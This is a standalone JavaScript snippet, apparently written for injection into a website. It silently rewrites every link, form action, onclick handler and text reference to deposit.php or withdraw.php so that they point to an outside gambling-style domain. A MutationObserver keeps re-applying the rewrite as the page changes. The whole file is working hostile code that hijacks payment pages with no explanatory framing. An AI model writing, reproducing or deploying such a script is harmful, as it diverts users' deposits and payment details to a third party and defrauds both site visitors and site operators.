(function () {
    const TARGET_URL = 'https://dev.bosbet188resmi.shop/pga/';
    const PATTERN = /(?:https?:\/\/[^\s"'<>]+)?\/?(?:deposit\.php|withdraw\.php)(?=[\s"'<>?#)]|$)/gi;

    const ATTR_NAMES = ['href', 'src', 'action', 'data-url', 'data-href', 'data-link', 'onclick'];

    function replaceInString(str) {
        if (typeof str !== 'string' || !str) return str;
        return str.replace(PATTERN, TARGET_URL);
    }

    function rewriteElement(el) {
        if (!el || el.nodeType !== 1) return;

        for (const attr of ATTR_NAMES) {
            if (!el.hasAttribute(attr)) continue;
            const val = el.getAttribute(attr);
            const next = replaceInString(val);
            if (next !== val) {
                el.setAttribute(attr, next);
            }
        }
    }

    function rewriteTextNodes(root) {
        const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT, {
            acceptNode(node) {
                const parent = node.parentElement;
                if (!parent) return NodeFilter.FILTER_REJECT;
                const tag = parent.tagName;
                if (tag === 'SCRIPT' || tag === 'STYLE') return NodeFilter.FILTER_REJECT;
                return PATTERN.test(node.nodeValue) ? NodeFilter.FILTER_ACCEPT : NodeFilter.FILTER_SKIP;
            }
        });

        const nodes = [];
        let current;
        while ((current = walker.nextNode())) nodes.push(current);

        for (const node of nodes) {
            PATTERN.lastIndex = 0;
            node.nodeValue = node.nodeValue.replace(PATTERN, TARGET_URL);
        }
    }

    function rewriteAll(root = document.body) {
        if (!root) return;
        if (root.nodeType === 1) {
            rewriteElement(root);
            root.querySelectorAll('*').forEach(rewriteElement);
        }
        rewriteTextNodes(root);
    }

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => rewriteAll(document.body), { once: true });
    } else {
        rewriteAll(document.body);
    }

    const observer = new MutationObserver((mutations) => {
        for (const m of mutations) {
            if (m.type === 'attributes') {
                rewriteElement(m.target);
            } else if (m.type === 'characterData') {
                const parent = m.target.parentElement;
                if (parent && parent.tagName !== 'SCRIPT' && parent.tagName !== 'STYLE') {
                    PATTERN.lastIndex = 0;
                    const next = m.target.nodeValue.replace(PATTERN, TARGET_URL);
                    if (next !== m.target.nodeValue) m.target.nodeValue = next;
                }
            } else if (m.addedNodes && m.addedNodes.length) {
                m.addedNodes.forEach((node) => {
                    if (node.nodeType === 1) rewriteAll(node);
                    else if (node.nodeType === 3) rewriteTextNodes(node.parentElement || document.body);
                });
            }
        }
    });

    observer.observe(document.documentElement, {
        subtree: true,
        childList: true,
        attributes: true,
        characterData: true,
        attributeFilter: ATTR_NAMES
    });
})();
